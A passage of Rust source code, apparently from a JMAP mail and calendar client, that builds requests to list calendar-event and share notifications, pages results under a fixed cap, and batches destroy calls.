            ["CalendarEventNotification/get", {"accountId": account, "#ids": {"resultOf": "0", "name": "CalendarEventNotification/query", "path": "/ids"}, "properties": EVENT_PROPERTIES}, "1"],
        ])
    }

    /// `type`/set destroy, maxObjectsInSet at a time (client.ts:8124-8133, 8463-8471).
    pub fn destroy_calls(ty: &str, account: &str, ids: &[String], max: usize) -> Vec<Value> {
        ids.chunks(max.max(1)).map(|b| json!([[format!("{ty}/set"), {"accountId": account, "destroy": b}, "0"]])).collect()
    }

    /// The /get list of a list response, or the server's error.
    fn listed(r: &[Value], get: &str) -> Result<(Vec<Value>, usize), String> {
        let g = r.iter().find(|x| x[0] == get);
        let q = r.iter().find(|x| x[0].as_str().is_some_and(|m| m.ends_with("/query")));
        match (q, g) {
            (Some(q), Some(g)) => Ok((g[1]["list"].as_array().cloned().unwrap_or_default(), q[1]["ids"].as_array().map(|a| a.len()).unwrap_or(0))),
            _ => Err(r.iter().find(|x| x[0] == "error").map(|e| crate::jmap::method_error(&e[1])).unwrap_or_else(|| "Failed to load notifications".into())),
        }
    }

    /// Bulwark caps the pages as listPrincipals does, so a server ignoring `position` cannot loop.
    const MAX_NOTIFICATIONS: usize = 20000;

    pub fn list_shares(c: &Client) -> Result<Vec<Value>, String> {
        Ok(listed(&c.request(share_list_calls(&c.account))?, "ShareNotification/get")?.0)
    }

    pub fn list_events(c: &Client) -> Result<Vec<Value>, String> {
        let acc = c.account_for(crate::calendar::CAL);
        let limit = c.max_get();
        let mut out = vec![];
        let mut position = 0;
        while position < MAX_NOTIFICATIONS {
            let (list, n) = listed(&c.request(event_page_calls(&acc, position, limit))?, "CalendarEventNotification/get")?;
            out.extend(list);
            if n < limit { break; }
            position += limit;
        }
        Ok(out)
    }
}
